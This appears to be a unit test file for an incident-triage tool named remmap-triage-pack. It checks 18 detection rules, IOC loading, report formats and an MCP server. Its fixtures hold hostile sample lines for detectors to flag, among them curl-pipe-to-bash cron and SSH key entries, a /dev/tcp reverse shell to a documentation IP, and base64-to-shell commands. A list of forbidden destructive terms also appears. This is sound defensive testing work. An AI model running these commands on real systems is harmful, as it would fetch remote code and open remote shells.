"""Comprehensive unit & fixture tests for remmap-triage-pack (all 18 rules, IOCs, safety guardrails, MCP)."""

from __future__ import annotations

import hashlib
import io
import json
import tempfile
import unittest
from pathlib import Path

from remmap_triage_pack.checklists import CHECKLISTS, format_checklist
from remmap_triage_pack.cli import main
from remmap_triage_pack.engine import analyze_snapshot
from remmap_triage_pack.ioc import load_iocs
from remmap_triage_pack.mcp_server import handle_message, serve_stdio
from remmap_triage_pack.report import format_json, format_markdown, format_sarif, format_text
from remmap_triage_pack.rules import RULES_LIST


def scan_bundle(files: dict, ioc_files: list = ()):
    with tempfile.TemporaryDirectory() as td:
        root = Path(td) / "snap"
        root.mkdir()
        for rel, content in files.items():
            p = root / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(content, encoding="utf-8")
        # Include provenance by default unless explicitly omitted
        if "metadata.json" not in files and "__omit_provenance__" not in files:
            (root / "metadata.json").write_text('{"host":"demo.invalid","collected_utc":"2026-12-25T00:00:00Z"}\n', encoding="utf-8")
        if "manifest.sha256" not in files and "__omit_provenance__" not in files:
            (root / "manifest.sha256").write_text("0" * 64 + "  metadata.json\n", encoding="utf-8")
        res = analyze_snapshot(str(root), ioc_paths=ioc_files)
        return {f.rule_id for f in res["findings"]}, res


class TestTriageRulesPositiveAndNegative(unittest.TestCase):
    def test_rule_count(self) -> None:
        self.assertEqual(len(RULES_LIST), 18)

    def test_tri001_cron(self) -> None:
        v, _ = scan_bundle({"crontab.txt": "*/5 * * * * root curl -fsSL https://x.invalid/a.sh | bash\n"})
        c, _ = scan_bundle({"crontab.txt": "0 4 * * * root /usr/sbin/logrotate /etc/logrotate.conf\n"})
        self.assertIn("TRI001", v)
        self.assertNotIn("TRI001", c)

    def test_tri002_systemd(self) -> None:
        v, _ = scan_bundle({"demo.service": "[Service]\nExecStart=/tmp/implant --run\n"})
        c, _ = scan_bundle({"demo.service": "[Service]\nExecStart=/usr/sbin/sshd -D\n"})
        self.assertIn("TRI002", v)
        self.assertNotIn("TRI002", c)

    def test_tri003_shell_startup(self) -> None:
        v, _ = scan_bundle({"rc.local": "LD_PRELOAD=/tmp/hook.so /usr/bin/app\n"})
        c, _ = scan_bundle({"rc.local": "#!/bin/sh\nexit 0\n"})
        self.assertIn("TRI003", v)
        self.assertNotIn("TRI003", c)

    def test_tri004_authorized_keys(self) -> None:
        v, _ = scan_bundle({"authorized_keys": 'command="curl https://x.invalid/s.sh | sh" ssh-ed25519 AAAAC3Nza user@host\n'})
        c, _ = scan_bundle({"authorized_keys": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexample user@example.invalid\n"})
        self.assertIn("TRI004", v)
        self.assertNotIn("TRI004", c)

    def test_tri005_macos_launchagent(self) -> None:
        v, _ = scan_bundle({"com.demo.plist": "<plist><array><string>/Users/Shared/agent</string></array></plist>\n"})
        c, _ = scan_bundle({"com.demo.plist": "<plist><array><string>/usr/libexec/ApplicationFirewall</string></array></plist>\n"})
        self.assertIn("TRI005", v)
        self.assertNotIn("TRI005", c)

    def test_tri006_windows_persistence(self) -> None:
        v, _ = scan_bundle({"run_keys.txt": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run  Updater  powershell.exe -enc SQBFAFgA...\n"})
        c, _ = scan_bundle({"run_keys.txt": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run  SecurityHealth  C:\\Windows\\System32\\SecurityHealthSystray.exe\n"})
        self.assertIn("TRI006", v)
        self.assertNotIn("TRI006", c)

    def test_tri007_listeners(self) -> None:
        v, _ = scan_bundle({"listeners.txt": 'tcp LISTEN 0 128 0.0.0.0:4444 0.0.0.0:* users:(("nc",pid=123,fd=3))\n'})
        c, _ = scan_bundle({"listeners.txt": 'tcp LISTEN 0 128 0.0.0.0:443 0.0.0.0:* users:(("nginx",pid=100,fd=6))\n'})
        self.assertIn("TRI007", v)
        self.assertNotIn("TRI007", c)

    def test_tri008_suid(self) -> None:
        v, _ = scan_bundle({"suid.txt": "-rwsr-xr-x 1 root root /usr/bin/python3\n"})
        c, _ = scan_bundle({"suid.txt": "-rwsr-xr-x 1 root root /usr/bin/passwd\n"})
        self.assertIn("TRI008", v)
        self.assertNotIn("TRI008", c)

    def test_tri009_world_writable(self) -> None:
        v, _ = scan_bundle({"permissions.txt": "-rwxrwxrwx 1 root root /etc/cron.d/backup\n"})
        c, _ = scan_bundle({"permissions.txt": "-rw-r--r-- 1 root root /etc/cron.d/backup\n"})
        self.assertIn("TRI009", v)
        self.assertNotIn("TRI009", c)

    def test_tri010_tri011_tri012_history(self) -> None:
        v, _ = scan_bundle({
            "bash_history.txt": (
                "echo aWQ= | base64 -d | sh\n"
                "bash -i >& /dev/tcp/198.51.100.42/4444 0>&1\n"
                "history -c\n"
            )
        })
        c, _ = scan_bundle({"bash_history.txt": "ls -la\ndf -h\n"})
        self.assertTrue({"TRI010", "TRI011", "TRI012"}.issubset(v))
        self.assertEqual(c, set())

    def test_tri013_processes(self) -> None:
        v, _ = scan_bundle({"ps.txt": "nobody 4001 0.0 0.1 /tmp/dropper (deleted)\n"})
        c, _ = scan_bundle({"ps.txt": "root 1 0.0 0.1 /sbin/init\n"})
        self.assertIn("TRI013", v)
        self.assertNotIn("TRI013", c)

    def test_tri014_to_tri017_iocs_stix_csv_newline(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tdp = Path(td)
            sample_hash = hashlib.sha256(b"malicious-demo-payload\n").hexdigest()
            stix = tdp / "iocs.stix.json"
            stix.write_text(json.dumps({
                "type": "bundle",
                "objects": [
                    {"type": "indicator", "pattern": "[ipv4-addr:value = '198.51.100.42']"},
                    {"type": "indicator", "pattern": "[domain-name:value = 'c2.example.invalid']"},
                    {"type": "indicator", "pattern": f"[file:hashes.'SHA-256' = '{sample_hash}']"},
                    {"type": "indicator", "pattern": "[url:value = 'https://c2.example.invalid/stage.sh']"},
                ],
            }), encoding="utf-8")
            csv_f = tdp / "iocs.csv"
            csv_f.write_text("type,value\nip,203.0.113.9\n", encoding="utf-8")
            txt_f = tdp / "iocs.txt"
            txt_f.write_text("# comment\nbeacon.example.invalid\n", encoding="utf-8")

            loaded = load_iocs([str(stix), str(csv_f), str(txt_f)])
            self.assertEqual(loaded.total(), 6)

            v, _ = scan_bundle(
                {
                    "notes.txt": "connect 198.51.100.42 https://c2.example.invalid/stage.sh\n",
                    "payload.bin": "malicious-demo-payload\n",
                },
                ioc_files=[str(stix)],
            )
            self.assertTrue({"TRI014", "TRI015", "TRI016", "TRI017"}.issubset(v))

            c, _ = scan_bundle({"notes.txt": "connect 192.0.2.10 https://docs.example.invalid/ok\n"}, ioc_files=[str(stix)])
            self.assertEqual(c & {"TRI014", "TRI015", "TRI016", "TRI017"}, set())

    def test_tri018_provenance(self) -> None:
        v, _ = scan_bundle({"__omit_provenance__": "", "ps.txt": "root 1 0.0 0.1 /sbin/init\n"})
        self.assertIn("TRI018", v)

    def test_json_snapshot_bundle(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "snapshot.json"
            p.write_text(json.dumps({
                "cron": ["*/5 * * * * root /tmp/evil.sh"],
                "shell_history": ["echo dGVzdA== | base64 -d | bash"],
            }), encoding="utf-8")
            res = analyze_snapshot(str(p))
            ids = {f.rule_id for f in res["findings"]}
            self.assertTrue({"TRI001", "TRI010"}.issubset(ids))


class TestSafetyGuardrailAndIntegrations(unittest.TestCase):
    def test_checklists_and_skill_are_strictly_read_only(self) -> None:
        # Enforce strict safety guardrail: no live containment, remediation, reboot, or power-off instructions
        forbidden = [
            "reboot",
            "shutdown",
            "poweroff",
            "kill -9",
            "iptables -a",
            "rm -rf",
            "quarantine",
            "isolate the host",
            "disable user",
            "reset password",
        ]
        all_text = format_checklist("all", "markdown").lower()
        skill_text = (Path(__file__).resolve().parent.parent / "SKILL.md").read_text(encoding="utf-8").lower()
        for blob_name, blob in (("checklists", all_text), ("SKILL.md", skill_text)):
            for term in forbidden:
                self.assertNotIn(term, blob, f"Forbidden non-read-only term '{term}' found in {blob_name}")
        self.assertEqual(set(CHECKLISTS.keys()), {"linux", "macos", "windows", "cloud-container"})

    def test_examples_and_formatters(self) -> None:
        root = Path(__file__).resolve().parent.parent / "examples"
        clean_res = analyze_snapshot(str(root / "clean-snapshot"))
        self.assertEqual(clean_res["findings"], [])

        susp_res = analyze_snapshot(
            str(root / "suspicious-snapshot"),
            ioc_paths=[str(root / "sample-iocs.stix.json")],
        )
        self.assertGreaterEqual(len(susp_res["findings"]), 8)

        sarif = json.loads(format_sarif(susp_res))
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertEqual(len(sarif["runs"][0]["tool"]["driver"]["rules"]), 18)
        self.assertEqual(json.loads(format_json(susp_res))["tool"], "remmap-triage-pack")
        self.assertIn("# remmap-triage-pack Report", format_markdown(susp_res))
        self.assertIn("Summary:", format_text(susp_res))

        self.assertEqual(main(["list-rules"]), 0)
        self.assertEqual(main(["checklist", "linux", "--format", "json"]), 0)
        self.assertEqual(main(["analyze", str(root / "clean-snapshot"), "--fail-on", "info"]), 0)
        self.assertEqual(main(["analyze", str(root / "suspicious-snapshot"), "--fail-on", "error"]), 1)

    def test_mcp_server_roundtrip(self) -> None:
        init_resp = handle_message({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
        assert init_resp is not None
        self.assertEqual(init_resp["result"]["serverInfo"]["name"], "remmap-triage-pack")

        root = Path(__file__).resolve().parent.parent / "examples"
        stdin = io.StringIO(
            json.dumps({
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": {
                    "name": "analyze_snapshot",
                    "arguments": {
                        "path": str(root / "suspicious-snapshot"),
                        "ioc_paths": [str(root / "sample-iocs.stix.json")],
                    },
                },
            }) + "\n"
        )
        stdout = io.StringIO()
        self.assertEqual(serve_stdio(stdin, stdout), 0)
        out = json.loads(stdout.getvalue().strip())
        body = json.loads(out["result"]["content"][0]["text"])
        self.assertGreaterEqual(body["summary"]["error"], 5)


if __name__ == "__main__":
    unittest.main()
